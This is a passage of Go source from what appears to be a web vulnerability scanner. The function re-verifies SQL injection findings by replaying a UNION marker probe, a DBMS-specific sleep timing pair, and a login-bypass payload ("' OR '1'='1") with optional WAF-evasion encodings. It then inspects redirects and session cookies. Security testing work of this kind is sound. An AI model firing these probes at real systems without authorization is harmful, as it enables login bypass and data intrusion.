		if res != nil && strings.Contains(res.Body, "SHIKARI_UNION_7x9") && !strings.Contains(base.Body, "SHIKARI_UNION_7x9") {
			return true, fmt.Sprintf("reproduced: UNION marker returned with %d columns", cols)
		}
		return false, "UNION marker not returned on re-probe"
	case "time":
		// Same TRUE/FALSE sleep pair as the runner, per the
		// proof's DBMS (fallback MySQL when absent).
		dbms := proofField(cd.Proof, "dbms=")
		if dbms == "" {
			dbms = "mysql"
		}
		sleep, control, ok := sqliSleepPair(dbms)
		if !ok {
			return false, "no sleep probe for DBMS " + dbms
		}
		resSlow, durSlow := send(sleep)
		if resSlow == nil {
			return false, "sleep re-probe failed"
		}
		resFast, durFast := send(control)
		if resFast != nil && durSlow > 4*time.Second && durFast < 2*time.Second && baseDur < 2*time.Second {
			return true, fmt.Sprintf("reproduced: SLEEP payload took %v, control %v, baseline %v", durSlow, durFast, baseDur)
		}
		return false, "no timing delay on re-probe"
	case "login-bypass":
		// Same full-form bypass as the runner: baseline form,
		// then the bypass payload in the target field — with
		// the runner's recorded delivery (Resilience Phase C
		// C4a, §4.6: the proof's encoding= / bypass= token
		// rebuilds the variant; a plain proof replays plain).
		// Then the session-establishment GET is replayed too
		// (the §4.3 rule — not-auth on replay FAILS the
		// reconfirm). The session cookie value is never
		// written into a proof, so the replay rebuilds it from
		// the fresh POST response, like the runner.
		baseB, _ := sqliDeepSendForm(c, c.Scope, pt, BaselineMarker, true)
		if baseB == nil {
			return false, "bypass baseline re-fetch failed"
		}
		replayVariant := bypass
		if enc != "" {
			replayVariant = waf.Variant{ID: enc, Family: waf.FamilyEncoding}
		}
		res, _ := sqliDeepLoginSend(c, c.Scope, pt, "' OR '1'='1", replayVariant, true)
		if res == nil {
			return false, "bypass re-probe failed"
		}
		loc := res.Headers.Get("Location")
		baseLoc := baseB.Headers.Get("Location")
		away := (res.Status == 302 || res.Status == 303) && loc != "" && !strings.Contains(strings.ToLower(loc), "login") && loc != baseLoc
		newCookie := len(res.Headers.Values("Set-Cookie")) > len(baseB.Headers.Values("Set-Cookie"))
		if away || newCookie {
			verdict, _ := sqliDeepSessionCheck(c, pt, res, time.Sleep, "")
			if verdict == "not-auth" {
				return false, "session GET shows login form again — not authenticated"
			}
			return true, fmt.Sprintf("reproduced: bypass moved the login from status %d to %d (Location %q) [session %s]", baseB.Status, res.Status, loc, verdict)
		}
		return false, "no session/redirect change on re-probe"
	default:
		return false, "unknown SQLi scenario " + scenario
	}
}
